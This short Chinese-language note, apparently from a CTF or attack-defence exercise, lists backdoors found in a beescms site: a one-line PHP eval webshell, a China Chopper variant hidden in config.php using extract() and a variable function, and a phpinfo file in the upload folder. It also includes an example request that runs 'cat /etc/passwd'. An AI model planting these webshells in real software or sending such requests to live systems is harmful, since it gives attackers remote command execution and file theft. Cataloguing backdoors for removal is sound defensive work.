# web2模板1漏洞

beescms

# 1.\html\.a.php

```
<?php @eval($_REQUEST['c']);
?>
```

# 2.\html\includes\config.php

```
<?php 
echo 'hello world';
extract($_REQUEST);
@$d($_POST[c]);
?>
```

攻击原理

这是中国菜刀（China Chopper） 的经典变种，属于一句话木马。攻击流程：

1. 攻击者发送 POST 请求：POST /target.php?d=system，Body: c=cat /etc/passwd

2. extract($_REQUEST) 将 $d 设为 "system"

3. $d($_POST['c']) 等价于 system("cat /etc/passwd")

4. 任意系统命令被执行

# 3.\html\upload\img\201807291837276598.php

phpinfo()

---

/includes/fun.php
